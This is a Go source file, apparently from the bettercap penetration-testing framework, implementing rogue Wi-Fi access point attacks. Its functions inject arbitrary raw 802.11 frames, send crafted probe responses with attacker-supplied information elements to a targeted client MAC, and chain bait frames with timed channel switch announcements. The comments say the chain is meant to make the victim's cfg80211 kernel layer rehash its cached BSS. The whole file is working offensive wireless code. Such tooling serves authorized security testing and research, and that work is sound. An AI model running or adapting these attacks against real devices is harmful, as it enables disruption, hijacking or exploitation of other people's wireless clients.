//go:build linux

package wifi

import (
	"context"
	"encoding/hex"
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
)

const (
	rogueMoveCSARounds   = 30
	rogueMoveCSAInterval = 10 * time.Millisecond
	// Driver/firmware scan results can be delivered to cfg80211 after the
	// scan dwell ends. Give the bait time to enter the BSS cache before a CSA
	// asks cfg80211 to rehash the associated BSS.
	rogueBaitSettleDelay = time.Second
)

func (mod *WiFiModule) rogueRaw(encoded string) error {
	if !mod.rogue.running.Load() || mod.rawTransport == nil {
		return errNotRunning
	}
	mpdu, err := hex.DecodeString(encoded)
	if err != nil {
		return fmt.Errorf("wifi.rogue.raw: invalid hexadecimal frame: %w", err)
	}
	if len(mpdu) < minMPDULength {
		return fmt.Errorf("wifi.rogue.raw: frame too short to be 802.11 (%d bytes, at least %d required)", len(mpdu), minMPDULength)
	}
	if err := mod.requiresInjection("wifi.rogue.raw"); err != nil {
		return err
	}
	// The rogue transport expects radiotap followed by the MPDU, like every
	// other frame it sends. An empty radiotap header preserves the supplied
	// frame bytes exactly.
	data := append([]byte{0, 0, 8, 0, 0, 0, 0, 0}, mpdu...)
	if err := mod.rawTransport.Send(data); err != nil {
		mod.Session.Queue.TrackError()
		return err
	}
	mod.Debug("sent %d-byte raw frame on the rogue channel", len(mpdu))
	return nil
}

func (mod *WiFiModule) rogueProbe(clientMac, ssid string, channel int, extraHex string) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}
	client, err := net.ParseMAC(network.NormalizeMac(clientMac))
	if err != nil {
		return fmt.Errorf("could not parse client MAC %s: %v", clientMac, err)
	}
	if ssid == "-" {
		ssid = ""
	}
	if len(ssid) > 32 {
		return fmt.Errorf("SSID is longer than 32 bytes")
	}
	if channel < 1 || channel > 255 || network.Dot11Chan2Freq(channel) == 0 {
		return fmt.Errorf("%d is not a valid wifi channel", channel)
	}
	var extraIEs []byte
	if extraHex != "" {
		if extraIEs, err = hex.DecodeString(extraHex); err != nil {
			return fmt.Errorf("wifi.rogue.probe: invalid hexadecimal IEs: %w", err)
		}
	}
	if err := mod.rogue.ap.SendCustomProbeResponse(client, ssid, channel, extraIEs); err != nil {
		return err
	}
	mod.Info("sent custom probe response to %s (ssid:%q channel:%d, %d extra bytes) on the rogue channel",
		client, ssid, channel, len(extraIEs))
	return nil
}

func (mod *WiFiModule) rogueMove(channel int) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}
	if channel < 1 || channel > 255 || network.Dot11Chan2Freq(channel) == 0 {
		return fmt.Errorf("%d is not a valid wifi channel", channel)
	}

	mod.rogue.moveMu.Lock()
	defer mod.rogue.moveMu.Unlock()

	ap := mod.rogue.ap
	current := ap.Channel()
	if channel == current {
		return fmt.Errorf("the rogue AP is already on channel %d", channel)
	}

	mod.Info("moving rogue AP from channel %d to channel %d ...", current, channel)
	sent, err := ap.SendCSA(channel, rogueMoveCSARounds, rogueMoveCSAInterval)
	if err != nil {
		return err
	}
	if err := mod.moveRogueRadio(channel); err != nil {
		return fmt.Errorf("could not move rogue radio to channel %d: %w", channel, err)
	}
	ap.SetChannel(channel)
	mod.State.Store("channel", channel)
	mod.rogue.setActiveChannel(channel)
	mod.Info("rogue AP moved to channel %d (%d CSA frames sent)", channel, sent)
	return nil
}

// moveRogueRadio retunes the kernel interface, IBSS shadow or AP shadow to
// channel. The caller updates the RogueAP channel after this succeeds.
func (mod *WiFiModule) moveRogueRadio(channel int) error {
	if mod.ibssShadow {
		return mod.joinIBSSShadow(channel, nil)
	}
	if mod.apShadow {
		return mod.moveAPShadow(channel)
	}
	if mod.radio != nil {
		return mod.radio.SetChannel(channel)
	}
	if mod.iface != nil {
		return network.SetInterfaceChannel(mod.iface.Name(), channel)
	}
	return fmt.Errorf("no rogue radio available")
}

func (mod *WiFiModule) rogueBait(clientMac string, channel int) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}
	client, err := net.ParseMAC(network.NormalizeMac(clientMac))
	if err != nil {
		return fmt.Errorf("could not parse client MAC %s: %v", clientMac, err)
	}
	err, timeout := mod.IntParam("wifi.rogue.bait.timeout")
	if err != nil {
		return err
	}
	if timeout <= 0 {
		return fmt.Errorf("wifi.rogue.bait.timeout must be greater than zero")
	}
	ap := mod.rogue.ap
	if channel < 1 || channel > 255 || network.Dot11Chan2Freq(channel) == 0 {
		return fmt.Errorf("%d is not a valid wifi channel", channel)
	}

	mod.Info("arming bait for %s -> channel %d (waiting up to %ds for a probe request) ...", client, channel, timeout)
	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(timeout)*time.Second)
	defer cancel()
	observed, err := ap.WaitBait(ctx, client, channel)
	if err != nil {
		return fmt.Errorf("bait %s -> channel %d: %w", client, channel, err)
	}
	// Let any in-flight scan complete so the driver reports the bait BSS to
	// cfg80211 before the chain sends its CSA.
	time.Sleep(rogueBaitSettleDelay)
	if observed {
		mod.Info("bait sent for %s -> channel %d", client, channel)
	} else {
		mod.Info("bait window complete for %s -> channel %d (no probe request observed; frames were sent continuously)", client, channel)
	}
	return nil
}

func (mod *WiFiModule) rogueChain(clientMac string, firstChannel, secondChannel int) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}
	ap := mod.rogue.ap
	current := ap.Channel()
	if firstChannel == current {
		return fmt.Errorf("first bait channel must differ from the current rogue channel %d", current)
	}
	if secondChannel == firstChannel {
		return fmt.Errorf("bait channels must differ")
	}
	if firstChannel < 1 || firstChannel > 255 || network.Dot11Chan2Freq(firstChannel) == 0 {
		return fmt.Errorf("%d is not a valid wifi channel", firstChannel)
	}
	if secondChannel < 1 || secondChannel > 255 || network.Dot11Chan2Freq(secondChannel) == 0 {
		return fmt.Errorf("%d is not a valid wifi channel", secondChannel)
	}

	mod.Info("rogue chain stage 1/2: bait for channel %d", firstChannel)
	if err := mod.rogueBait(clientMac, firstChannel); err != nil {
		return err
	}
	if err := mod.rogueMove(firstChannel); err != nil {
		return err
	}
	mod.Info("rogue chain stage 2/2: bait for channel %d", secondChannel)
	if err := mod.rogueBait(clientMac, secondChannel); err != nil {
		return err
	}
	if err := mod.rogueMove(secondChannel); err != nil {
		return err
	}
	return nil
}
